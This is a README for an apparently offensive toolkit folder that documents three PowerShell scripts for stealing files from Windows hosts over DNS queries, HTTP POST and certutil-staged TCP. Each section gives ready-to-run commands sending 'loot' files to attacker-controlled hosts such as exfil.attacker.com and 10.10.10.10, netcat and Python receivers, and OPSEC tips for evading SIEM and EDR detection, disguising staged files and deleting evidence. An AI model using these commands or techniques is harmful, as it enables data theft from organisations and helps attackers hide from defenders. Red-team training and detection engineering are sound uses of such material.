# exfil/

Data exfiltration over three channels: DNS, HTTP/HTTPS, and TCP with certutil staging. All use tools present on every default Windows install — `nslookup`, `Invoke-WebRequest`/`WebClient`, `certutil.exe`, and `.NET` `TcpClient`.

---

## Scripts

### `dns_exfil.ps1` — Exfiltration over DNS queries

**ATT&CK:** T1048.003 — Exfiltration Over Alternative Protocol: Exfiltration Over DNS

Encodes a file as base64url and transmits it in chunks as DNS subdomain queries to an attacker-controlled domain. The data travels inside the query label — not in the response — so NXDOMAIN replies are expected and harmless. Effective when outbound TCP is blocked but DNS is permitted (common in corporate environments).

```powershell
# Exfiltrate a file using system resolver
.\dns_exfil.ps1 -File C:\Windows\Temp\loot.txt -Domain exfil.attacker.com

# Use attacker-controlled resolver, 500ms delay
.\dns_exfil.ps1 -File C:\sensitive.zip -Domain exfil.attacker.com -Server 10.10.10.10 -DelayMs 500

# Smaller chunks for restrictive DNS (default 45)
.\dns_exfil.ps1 -File C:\data.txt -Domain d.attacker.com -ChunkSize 30
```

**Output:**
```
[*] Exfiltrating C:\Windows\Temp\loot.txt via DNS
    Encoded size : 2048 chars
    Chunks       : 46 x ~45 chars
    Domain       : *.exfil.attacker.com
    Resolver     : system

[+] Exfiltration complete — 46 queries sent.

[*] Reassemble on receiver (bash):
    grep 'exfil.attacker.com' dns.log | grep -oP '^[^.]+' | sort -t- -k1,1n | tr -d '\n' | tr -- '-_' '+/' | base64 -d > recovered
```

**Query format:** `<chunk>.<seq>-<total>.<domain>` — sequence numbers allow out-of-order reassembly.

**Receiver setup:** You need a domain with an authoritative DNS server you control. All queries for `*.exfil.attacker.com` hit your server.

```bash
# Capture on attacker's DNS server
tcpdump -i eth0 -n udp port 53 | grep exfil.attacker.com

# Or log with dnscat2, PowerDNS, or a Python DNS server
```

**How it works:**

```powershell
[Convert]::ToBase64String($bytes) -replace '\+','-' -replace '/','_' -replace '=',''
# Each chunk sent via: nslookup "$chunk.$seq-$total.$domain" [$server]
```

Base64url encoding (replacing `+`→`-`, `/`→`_`, stripping `=`) makes each label DNS-safe. Chunks are capped at 45 chars — well under the 63-char DNS label limit, leaving room for sequence metadata. `nslookup.exe` is the LoLBin; NXDOMAIN responses are suppressed.

**OPSEC:** Events 4688 (nslookup.exe, one per chunk). High query volume to a single domain triggers DNS anomaly alerts on most SIEM setups. Use `-DelayMs` and `-Server` to redirect through an attacker-controlled resolver.

---

### `http_exfil.ps1` — Exfiltration via HTTP POST

**ATT&CK:** T1048.002 — Exfiltration Over Web Service

Posts a file to a collector endpoint using `Invoke-WebRequest` / `WebClient`. Blends with normal web traffic. Supports multipart form upload (default) or raw base64 POST body. HTTPS encrypts the payload in transit. Custom headers enable authentication tokens.

```powershell
# Multipart upload (most compatible with collectors)
.\http_exfil.ps1 -File C:\Windows\Temp\loot.txt -Url http://10.10.10.10:8080/collect

# Base64 POST body — simpler receiver parsing, avoids multipart MIME inspection
.\http_exfil.ps1 -File C:\data.zip -Url http://10.10.10.10:8080/collect -Base64

# HTTPS with auth header, custom user-agent already set to Chrome-like string
.\http_exfil.ps1 -File C:\loot.txt -Url https://attacker.com/up -Headers @{"X-Token"="s3cr3t"}
```

**Output:**
```
[*] Exfiltrating C:\Windows\Temp\loot.txt (2048 bytes) → http://10.10.10.10:8080/collect
    Mode: multipart form upload (field: file)
[+] Delivered — multipart upload complete.
```

**Receiver setup:**

```python
# Minimal Python collector — saves raw POST body
python3 -c "
import http.server
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n=int(self.headers['Content-Length'])
        open('recv','ab').write(self.rfile.read(n))
        self.send_response(200); self.end_headers()
    def log_message(self,*a): pass
http.server.HTTPServer(('0.0.0.0',8080),H).serve_forever()"

# Netcat — captures raw HTTP request
nc -lvnp 8080
```

**How it works:**

Multipart upload is built manually from a `MemoryStream` — `Invoke-WebRequest`'s `-Form` parameter is PS 7+ only. The boundary is a random GUID. `WebClient.UploadData()` sends the raw bytes. For base64 mode, `[Convert]::ToBase64String()` encodes the file and `[Uri]::EscapeDataString()` URL-encodes it for the POST body. Default user-agent mimics Chrome to blend with browser traffic.

**OPSEC:** Events 4104. HTTP traffic blends with normal web activity. HTTPS encrypts payload content but not the destination IP/hostname. Default PS user-agent is fingerprinted by many EDR/DLP solutions — the `-UserAgent` default overrides it with a Chrome-like string.

---

### `certutil_exfil.ps1` — certutil-staged TCP exfiltration

**ATT&CK:** T1048 — Exfiltration Over C2 Channel

Two-phase exfiltration: encode the file with `certutil.exe -encode` (LoLBin, present on all Windows versions since XP), then stream the staged file over TCP via `.NET` `TcpClient`. Falls back to pure-PS base64 encoding if certutil is blocked. The receiver needs any TCP listener — no tools required on the sender beyond what's built in.

```powershell
# Receiver side (run first)
# nc -lvnp 4444 | base64 -d > recovered.zip

.\certutil_exfil.ps1 -File C:\Windows\Temp\loot.zip -ReceiverIp 10.10.10.10 -Port 4444

# Clean up staged file after transfer
.\certutil_exfil.ps1 -File C:\data.txt -ReceiverIp 10.10.10.10 -Port 4444 -Cleanup

# Custom stage path (blend filename with legit files)
.\certutil_exfil.ps1 -File C:\loot.zip -ReceiverIp 10.10.10.10 -Port 4444 -StagePath C:\Windows\Temp\svc.log -Cleanup
```

**Output:**
```
[*] certutil exfil: C:\Windows\Temp\loot.zip (51200 bytes)
    Receiver : 10.10.10.10:4444
    Stage    : C:\Windows\Temp\loot.zip.b64
[*] Encoding with certutil...
[+] Staged: C:\Windows\Temp\loot.zip.b64 (70146 bytes)
[*] Connecting to 10.10.10.10:4444...
[+] Transfer complete — 70146 bytes sent.
[+] Stage file removed: C:\Windows\Temp\loot.zip.b64
```

**How it works:**

```powershell
# Phase 1 — certutil LoLBin encodes to PEM-style base64
certutil -encode C:\loot.zip C:\Windows\Temp\loot.zip.b64

# Phase 2 — TcpClient streams the .b64 file
$stream.Write($stageData, 0, $stageData.Length)
```

`certutil -encode` produces a PEM-formatted file with `-----BEGIN/END CERTIFICATE-----` headers. The receiver strips these headers and base64-decodes to recover the original. The TCP transfer uses `.NET` `TcpClient` with `BeginConnect`/async wait — no `nc`, no `curl` on the sender.

**Decode on receiver:**
```bash
cat received | grep -v 'CERTIFICATE' | tr -d '\n' | base64 -d > recovered_file
```

**OPSEC:** Events 4688 (certutil.exe). `certutil -encode` is a well-known EDR detection signal. If certutil is blocked, the PS fallback activates silently. Use `-StagePath` with a benign-sounding filename and `-Cleanup` to remove evidence. TCP connection to non-standard ports is visible in firewall logs.

---

## Choosing a channel

| Channel | Works when | Blends as | Receiver needs | Admin? |
|---------|-----------|-----------|----------------|--------|
| `dns_exfil.ps1` | Only DNS outbound allowed | DNS traffic | Authoritative DNS + pcap | No |
| `http_exfil.ps1` | HTTP/HTTPS outbound allowed | Web traffic | Any HTTP server | No |
| `certutil_exfil.ps1` | Raw TCP outbound allowed | C2 traffic | nc / Python socket | No |
